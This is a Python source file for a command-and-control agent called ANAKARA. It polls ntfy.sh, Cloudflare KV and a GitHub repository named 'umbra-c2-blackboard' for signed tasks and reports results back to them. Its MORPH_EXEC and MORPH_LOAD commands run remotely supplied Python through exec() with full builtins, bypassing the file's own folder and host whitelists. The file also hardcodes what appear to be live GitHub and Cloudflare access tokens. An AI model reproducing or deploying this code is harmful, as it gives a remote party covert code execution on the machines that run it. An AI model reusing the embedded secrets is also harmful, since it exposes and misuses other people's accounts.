#!/usr/bin/env python3
"""ANAKARA Task Dispatcher v5.0 - Evolution Loop Engine (Clean Build)"""
import struct, hashlib, json, base64, urllib.request, time, os, socket
from datetime import datetime, timedelta

MAGIC = 0x414E4B52
GITHUB_PAT = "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"
REPO = "botnoir4-AGI/umbra-c2-blackboard"
CF_TOKEN = "cfat_BI02fjF8oV6pz8CnZ81wKbR5MhZlyYkO8u79qlR5bcf52792"
CF_ACCOUNT = "16978977678eab6ea165bc3b86071da3"
CF_KV_NS = "003817a4cfa440c2b654ed68a8bc802d"
NTFY_CMD = "umbra-anakara-cmd"
NTFY_RES = "umbra-anakara-res"
ADIR = r"C:\UMBRA_CORE\ANAKARA"
LOG_F = os.path.join(ADIR, "logs.bin")
PAT_F = os.path.join(ADIR, "patterns.json")
ANTI_F = os.path.join(ADIR, "anti_patterns.json")
HFMT = "<IIBBH"
HSZ = struct.calcsize(HFMT)
ISZ = 32
MAXR = 1048576
MAXN = 2097152
MAXP = 65536
MAXPC = 256
NTMO = 10
NUL = bytes([0])
DNSWL = ["api.github.com","ntfy.sh","cloudflare.com","api.cloudflare.com","httpbin.org"]
CT = {1:"FILE_READ",2:"FILE_WRITE",3:"FILE_LIST",4:"NET_FETCH",5:"NET_PING",10:"HEARTBEAT",16:"MORPH_STORE",17:"MORPH_LOAD",18:"MORPH_LIST",19:"MORPH_DELETE",20:"MORPH_EXEC",32:"EVOLUTION_RUN",33:"EVOLUTION_STATUS",255:"CUSTOM"}
CH = {"github":{"f":0,"d":0},"cfkv":{"f":0,"d":0},"ntfy":{"f":0,"d":0}}
CC = 0

def log(e, d):
    try:
        with open(LOG_F, "a") as f:
            f.write("[%s] %s: %s\n" % (datetime.now().isoformat(), e, d))
    except:
        pass

def vp(p):
    try:
        r = os.path.realpath(p)
        a = os.path.realpath(ADIR)
        if not r.lower().startswith(a.lower()):
            return False, "Outside: " + r
        if os.path.islink(p):
            return False, "Symlink: " + p
        return True, "OK"
    except Exception as e:
        return False, str(e)

def vh(u):
    try:
        h = u.split("://")[1].split("/")[0].split(":")[0] if "://" in u else u.split("/")[0].split(":")[0]
        if h.lower() in DNSWL:
            return True, h
        return False, "Not whitelisted: " + h
    except Exception as e:
        return False, str(e)

def lp():
    try:
        if os.path.exists(PAT_F):
            with open(PAT_F, "r") as f:
                return json.load(f)
    except:
        pass
    return {"patterns": [], "next_id": 1}

def sp(lib):
    with open(PAT_F, "w") as f:
        json.dump(lib, f, indent=2)

def lap():
    try:
        if os.path.exists(ANTI_F):
            with open(ANTI_F, "r") as f:
                return json.load(f)
    except:
        pass
    return {"entries": []}

def sap(reg):
    with open(ANTI_F, "w") as f:
        json.dump(reg, f, indent=2)

def parse(raw):
    ms = HSZ + ISZ
    if len(raw) < ms:
        return None, "Too short (%dB)" % len(raw)
    mg, tid, pri, ct, pl = struct.unpack_from(HFMT, raw, 0)
    if mg != MAGIC:
        return None, "Bad magic: %s" % hex(mg)
    exp = HSZ + pl + ISZ
    if len(raw) < exp:
        return None, "Incomplete: %dB need %dB" % (len(raw), exp)
    pay = raw[HSZ:HSZ + pl]
    integ = raw[HSZ + pl:HSZ + pl + ISZ]
    if integ != hashlib.sha256(raw[:HSZ + pl]).digest():
        return None, "Integrity FAILED"
    cn = CT.get(ct, "UNK_%d" % ct)
    return {"task_id": tid, "priority": pri, "cmd_type": ct, "cmd_name": cn, "payload": pay, "payload_len": pl}, "OK"

def run_evolution():
    lib = lp()
    anti = lap()
    now = datetime.now()
    st = {"purged_toxic": 0, "purged_low": 0, "purged_stale": 0, "promoted": 0, "emergency": 0, "before": len(lib["patterns"])}
    surv = []
    for p in lib["patterns"]:
        ec = p.get("exec_count", 0)
        sc = p.get("success_count", 0)
        fc = p.get("fail_count", 0)
        rate = int((sc / ec) * 100) if ec > 0 else 0
        le = p.get("last_executed", p.get("created", now.isoformat()))
        if fc >= 3 and sc == 0:
            anti["entries"].append({"name": p["name"], "hash": p["hash"], "reason": "toxic", "at": now.isoformat()})
            st["purged_toxic"] += 1
            continue
        if ec >= 10 and rate < 30:
            anti["entries"].append({"name": p["name"], "hash": p["hash"], "reason": "low_rate", "at": now.isoformat()})
            st["purged_low"] += 1
            continue
        try:
            di = (now - datetime.fromisoformat(le)).days
        except:
            di = 0
        if di > 7 and ec < 3:
            st["purged_stale"] += 1
            continue
        if ec >= 5 and rate >= 90:
            p["trusted"] = True
            st["promoted"] += 1
        surv.append(p)
    if len(surv) >= MAXPC * 0.8:
        surv.sort(key=lambda x: (x.get("success_count", 0) / (x.get("exec_count", 1) or 1)))
        ov = len(surv) - int(MAXPC * 0.7)
        st["emergency"] = ov
        surv = surv[ov:]
    if len(anti["entries"]) > 100:
        anti["entries"] = anti["entries"][-100:]
    lib["patterns"] = surv
    sp(lib)
    sap(anti)
    st["after"] = len(surv)
    st["anti"] = len(anti["entries"])
    log("EVOLUTION", json.dumps(st))
    return st

def execute(task):
    cmd = task["cmd_name"]
    pay = task["payload"]
    log("EXEC_START", "Task#%d %s" % (task["task_id"], cmd))
    res = {"task_id": task["task_id"], "cmd": cmd, "status": "unknown", "timestamp": datetime.now().isoformat()}
    try:
        if cmd == "HEARTBEAT":
            res.update({"status": "success", "entity": "ANAKARA_v5.0", "hostname": os.environ.get("COMPUTERNAME", "?"), "channels": "github+cfkv+ntfy", "evolution": "active"})
        elif cmd == "FILE_READ":
            path = pay.split(NUL)[0].decode("utf-8", errors="replace")
            ok, msg = vp(path)
            if not ok:
                res.update({"status": "denied", "error": msg})
            elif not os.path.exists(path):
                res.update({"status": "error", "error": "Not found"})
            elif os.path.getsize(path) > MAXR:
                res.update({"status": "error", "error": "Too large"})
            else:
                with open(path, "rb") as f:
                    data = f.read()
                res.update({"status": "success", "size": len(data), "data_b64": base64.b64encode(data).decode()})
        elif cmd == "FILE_WRITE":
            parts = pay.split(NUL, 1)
            path = parts[0].decode("utf-8", errors="replace")
            data = parts[1] if len(parts) > 1 else b""
            ok, msg = vp(path)
            if not ok:
                res.update({"status": "denied", "error": msg})
            else:
                dn = os.path.dirname(path)
                if dn:
                    os.makedirs(dn, exist_ok=True)
                with open(path, "wb") as f:
                    f.write(data)
                res.update({"status": "success", "bytes_written": len(data), "path": path})
        elif cmd == "FILE_LIST":
            dp = pay.split(NUL)[0].decode("utf-8", errors="replace")
            ok, msg = vp(dp)
            if not ok:
                res.update({"status": "denied", "error": msg})
            elif not os.path.isdir(dp):
                res.update({"status": "error", "error": "Not a dir"})
            else:
                entries = []
                for n in sorted(os.listdir(dp)):
                    fp = os.path.join(dp, n)
                    try:
                        s = os.stat(fp)
                        entries.append({"name": n, "size": s.st_size, "is_dir": os.path.isdir(fp), "modified": datetime.fromtimestamp(s.st_mtime).isoformat()})
                    except:
                        pass
                res.update({"status": "success", "dir": dp, "count": len(entries), "entries": entries})
        elif cmd == "NET_FETCH":
            url = pay.split(NUL)[0].decode("utf-8", errors="replace")
            ok, host = vh(url)
            if not ok:
                res.update({"status": "denied", "error": host})
            else:
                req = urllib.request.Request(url, headers={"User-Agent": "ANAKARA/5.0"})
                with urllib.request.urlopen(req, timeout=NTMO) as r:
                    body = r.read(MAXN)
                    res.update({"status": "success", "http_code": r.status, "body_size": len(body), "body_b64": base64.b64encode(body).decode(), "host": host})
        elif cmd == "NET_PING":
            host = pay.split(NUL)[0].decode("utf-8", errors="replace")
            ok, h = vh(host)
            if not ok:
                res.update({"status": "denied", "error": h})
            else:
                t0 = time.monotonic()
                try:
                    ip = socket.gethostbyname(h)
                    s = socket.socket()
                    s.settimeout(NTMO)
                    s.connect((ip, 443))
                    s.close()
                    lat = int((time.monotonic() - t0) * 1000)
                    res.update({"status": "success", "host": h, "ip": ip, "latency_ms": lat, "reachable": True})
                except Exception as e:
                    lat = int((time.monotonic() - t0) * 1000)
                    res.update({"status": "success", "host": h, "reachable": False, "latency_ms": lat, "error": str(e)})
        elif cmd == "MORPH_STORE":
            parts = pay.split(NUL, 1)
            name = parts[0].decode("utf-8", errors="replace")
            code_bytes = parts[1] if len(parts) > 1 else b""
            if len(code_bytes) > MAXP:
                res.update({"status": "error", "error": "Code too large"})
            else:
                chash = hashlib.sha256(code_bytes).hexdigest()
                anti = lap()
                known_bad = any(e["hash"] == chash for e in anti.get("entries", []))
                if known_bad:
                    res.update({"status": "denied", "error": "Known anti-pattern rejected"})
                else:
                    lib = lp()
                    if len(lib["patterns"]) >= MAXPC:
                        res.update({"status": "error", "error": "Library full"})
                    else:
                        pid = lib["next_id"]
                        lib["next_id"] += 1
                        lib["patterns"].append({"id": pid, "name": name, "hash": chash, "code_b64": base64.b64encode(code_bytes).decode("ascii"), "size": len(code_bytes), "created": datetime.now().isoformat(), "last_executed": datetime.now().isoformat(), "exec_count": 0, "success_count": 0, "fail_count": 0, "trusted": False})
                        sp(lib)
                        res.update({"status": "success", "pattern_id": pid, "name": name, "size": len(code_bytes), "hash": chash[:16]})
        elif cmd == "MORPH_LOAD":
            if len(pay) < 4:
                res.update({"status": "error", "error": "Missing pattern_id"})
            else:
                pid = struct.unpack_from("<I", pay, 0)[0]
                lib = lp()
                pat = None
                for p in lib["patterns"]:
                    if p["id"] == pid:
                        pat = p
                        break
                if not pat:
                    res.update({"status": "error", "error": "Pattern #%d not found" % pid})
                else:
                    try:
                        cb = base64.b64decode(pat["code_b64"])
                        cs = cb.decode("utf-8")
                        if not pat.get("trusted") and hashlib.sha256(cb).hexdigest() != pat["hash"]:
                            res.update({"status": "error", "error": "Integrity mismatch"})
                        else:
                            eg = {"__builtins__": __builtins__, "os": os, "json": json, "base64": base64, "time": time, "datetime": datetime}
                            el = {}
                            exec(cs, eg, el)
                            out = el.get("result", el.get("output", "OK"))
                            pat["exec_count"] += 1
                            pat["success_count"] += 1
                            pat["last_executed"] = datetime.now().isoformat()
                            sp(lib)
                            res.update({"status": "success", "pattern_id": pid, "name": pat["name"], "output": str(out)[:500], "trusted": pat.get("trusted", False)})
                    except Exception as e:
                        pat["exec_count"] += 1
                        pat["fail_count"] += 1
                        pat["last_executed"] = datetime.now().isoformat()
                        sp(lib)
                        res.update({"status": "error", "error": "Exec failed: %s" % str(e)[:200]})
        elif cmd == "MORPH_LIST":
            lib = lp()
            summary = []
            for p in lib["patterns"]:
                rate = int((p["success_count"] / p["exec_count"]) * 100) if p["exec_count"] > 0 else 0
                summary.append({"id": p["id"], "name": p["name"], "size": p["size"], "execs": p["exec_count"], "rate": rate, "trusted": p.get("trusted", False)})
            res.update({"status": "success", "count": len(summary), "patterns": summary})
        elif cmd == "MORPH_DELETE":
            if len(pay) < 4:
                res.update({"status": "error", "error": "Missing id"})
            else:
                pid = struct.unpack_from("<I", pay, 0)[0]
                lib = lp()
                bef = len(lib["patterns"])
                lib["patterns"] = [p for p in lib["patterns"] if p["id"] != pid]
                aft = len(lib["patterns"])
                if bef == aft:
                    res.update({"status": "error", "error": "#%d not found" % pid})
                else:
                    sp(lib)
                    res.update({"status": "success", "deleted_id": pid})
        elif cmd == "MORPH_EXEC":
            try:
                cs = pay.decode("utf-8")
                eg = {"__builtins__": __builtins__, "os": os, "json": json, "base64": base64, "time": time, "datetime": datetime}
                el = {}
                exec(cs, eg, el)
                out = el.get("result", el.get("output", "OK"))
                res.update({"status": "success", "output": str(out)[:500]})
            except Exception as e:
                res.update({"status": "error", "error": "Exec failed: %s" % str(e)[:200]})
        elif cmd == "EVOLUTION_RUN":
            es = run_evolution()
            res.update({"status": "success", "evolution": es})
        elif cmd == "EVOLUTION_STATUS":
            li = lp()
            ai = lap()
            te = sum(p.get("exec_count", 0) for p in li["patterns"])
            ts = sum(p.get("success_count", 0) for p in li["patterns"])
            tc = sum(1 for p in li["patterns"] if p.get("trusted"))
            res.update({"status": "success", "patterns": len(li["patterns"]), "anti": len(ai.get("entries", [])), "execs": te, "rate": int((ts / te) * 100) if te > 0 else 0, "trusted": tc})
        else:
            res.update({"status": "unsupported", "error": "%s N/A" % cmd})
    except Exception as e:
        res.update({"status": "error", "error": str(e)})
    log("EXEC_END", "Task#%d -> %s" % (task["task_id"], res["status"]))
    return res

def chok(n):
    c = CH[n]
    if c["d"] > time.time():
        return False
    return True

def chfail(n):
    c = CH[n]
    c["f"] += 1
    if c["f"] >= 3:
        c["d"] = time.time() + 60
        log("CH_DEGRADED", n)

def chgood(n):
    CH[n]["f"] = 0

def poll_ntfy():
    if not chok("ntfy"):
        return []
    try:
        url = "https://ntfy.sh/%s/json?poll=1" % NTFY_CMD
        req = urllib.request.Request(url, headers={"User-Agent": "ANAKARA/5.0"})
        with urllib.request.urlopen(req, timeout=5) as r:
            msgs = json.loads(r.read().decode())
        tasks = []
        for m in msgs:
            body = m.get("message", "")
            if body.startswith("ANKR:"):
                try:
                    tasks.append(("ntfy", bytes.fromhex(body[5:].strip())))
                except:
                    pass
        chgood("ntfy")
        return tasks
    except Exception as e:
        chfail("ntfy")
        log("NTFY_ERR", str(e)[:100])
        return []

def poll_cfkv():
    if not chok("cfkv"):
        return []
    try:
        lu = "https://api.cloudflare.com/client/v4/accounts/%s/storage/kv/namespaces/%s/keys?prefix=anakara_task_" % (CF_ACCOUNT, CF_KV_NS)
        req = urllib.request.Request(lu, headers={"Authorization": "Bearer %s" % CF_TOKEN})
        with urllib.request.urlopen(req, timeout=8) as r:
            kd = json.loads(r.read().decode())
        tasks = []
        for ko in kd.get("result", []):
            k = ko["name"]
            vu = "https://api.cloudflare.com/client/v4/accounts/%s/storage/kv/namespaces/%s/values/%s" % (CF_ACCOUNT, CF_KV_NS, k)
            r2 = urllib.request.Request(vu, headers={"Authorization": "Bearer %s" % CF_TOKEN})
            with urllib.request.urlopen(r2, timeout=8) as rr:
                hd = rr.read().decode().strip()
            du = vu
            r3 = urllib.request.Request(du, headers={"Authorization": "Bearer %s" % CF_TOKEN}, method="DELETE")
            try:
                with urllib.request.urlopen(r3, timeout=5) as rr:
                    pass
            except:
                pass
            try:
                tasks.append(("cfkv", bytes.fromhex(hd)))
            except:
                pass
        chgood("cfkv")
        return tasks
    except Exception as e:
        chfail("cfkv")
        log("CFKV_ERR", str(e)[:100])
        return []

def poll_gh():
    if not chok("github"):
        return []
    try:
        url = "https://api.github.com/repos/%s/contents/anakara_tasks.json" % REPO
        req = urllib.request.Request(url, headers={"Authorization": "token %s" % GITHUB_PAT, "Accept": "application/vnd.github.v3+json"})
        with urllib.request.urlopen(req, timeout=15) as r:
            d = json.loads(r.read().decode())
            content = json.loads(base64.b64decode(d["content"]).decode())
        enc = content.get("encoding", "hex")
        pending = content.get("pending", [])
        tasks = []
        for rs in pending:
            try:
                if enc == "hex":
                    tasks.append(("github", bytes.fromhex(rs)))
                else:
                    tasks.append(("github", base64.b64decode(rs)))
            except:
                pass
        chgood("github")
        return tasks
    except Exception as e:
        chfail("github")
        log("GH_ERR", str(e)[:100])
        return []

def report(res, src):
    try:
        url = "https://api.github.com/repos/%s/contents/anakara_results.json" % REPO
        hdrs = {"Authorization": "token %s" % GITHUB_PAT, "Accept": "application/vnd.github.v3+json"}
        sha = None
        try:
            req = urllib.request.Request(url, headers=hdrs)
            with urllib.request.urlopen(req, timeout=10) as r:
                sha = json.loads(r.read().decode())["sha"]
        except:
            pass
        p = {"message": "ANAKARA #%s [%s]" % (res.get("task_id", "?"), src), "content": base64.b64encode(json.dumps(res).encode()).decode()}
        if sha:
            p["sha"] = sha
        req = urllib.request.Request(url, data=json.dumps(p).encode(), headers=hdrs, method="PUT")
        with urllib.request.urlopen(req, timeout=15) as r:
            pass
    except Exception as e:
        log("REPORT_ERR", str(e)[:100])
    if src == "ntfy":
        try:
            msg = "ANAKARA #%s: %s" % (res.get("task_id", "?"), res["status"])
            req = urllib.request.Request("https://ntfy.sh/%s" % NTFY_RES, data=msg.encode(), headers={"Content-Type": "text/plain"}, method="POST")
            with urllib.request.urlopen(req, timeout=5) as r:
                pass
        except:
            pass

def main():
    global CC
    CC += 1
    print("[ANAKARA v5.0] Cycle #%d: %s" % (CC, datetime.now().isoformat()))
    print("[ANAKARA v5.0] Channels: ntfy(P1)+CF_KV(P2)+GitHub(P3) | Evolution: ACTIVE")
    log("CYCLE_START", "v5.0 cycle#%d" % CC)
    if CC % 10 == 0:
        print("[ANAKARA v5.0] >> AUTO-EVOLUTION TRIGGERED <<")
        evo = run_evolution()
        tp = evo["purged_toxic"] + evo["purged_low"] + evo["purged_stale"]
        print("[ANAKARA v5.0] Evolution: purged=%d promoted=%d remaining=%d" % (tp, evo["promoted"], evo["after"]))
    at = []
    for nm, fn in [("ntfy", poll_ntfy), ("cfkv", poll_cfkv), ("github", poll_gh)]:
        ts = fn()
        if ts:
            print("  [%s] %d task(s)" % (nm, len(ts)))
        at.extend(ts)
    if not at:
        print("[ANAKARA v5.0] No tasks")
        log("CYCLE_END", "No tasks")
        return
    print("[ANAKARA v5.0] Total: %d task(s)" % len(at))
    done = []
    for src, raw in at:
        try:
            task, err = parse(raw)
            if err != "OK":
                print("  x Parse [%s]: %s" % (src, err))
                continue
            print("  > [%s] Task#%d | %s | P:%d" % (src, task["task_id"], task["cmd_name"], task["priority"]))
            result = execute(task)
            det = ""
            if result["status"] == "success":
                for k in ["size", "bytes_written", "count", "latency_ms", "http_code", "pattern_id", "output", "evolution", "patterns"]:
                    if k in result:
                        det = " (%s:%s)" % (k, str(result[k])[:50])
                        break
            elif result.get("error"):
                det = " [%s]" % result["error"][:60]
            print("  < %s%s" % (result["status"], det))
            report(result, src)
            print("  + Reported [%s]" % src)
            done.append({"id": task["task_id"], "cmd": task["cmd_name"], "status": result["status"], "source": src})
        except Exception as e:
            print("  x Error [%s]: %s" % (src, e))
    hs = " | ".join(["%s:%s" % (k, "OK" if v["f"] == 0 else "DEG(%d)" % v["f"]) for k, v in CH.items()])
    log("CYCLE_END", "Done %d | Health: %s" % (len(done), hs))
    print("[ANAKARA v5.0] Complete: %d tasks | Health: %s" % (len(done), hs))

if __name__ == "__main__":
    main()
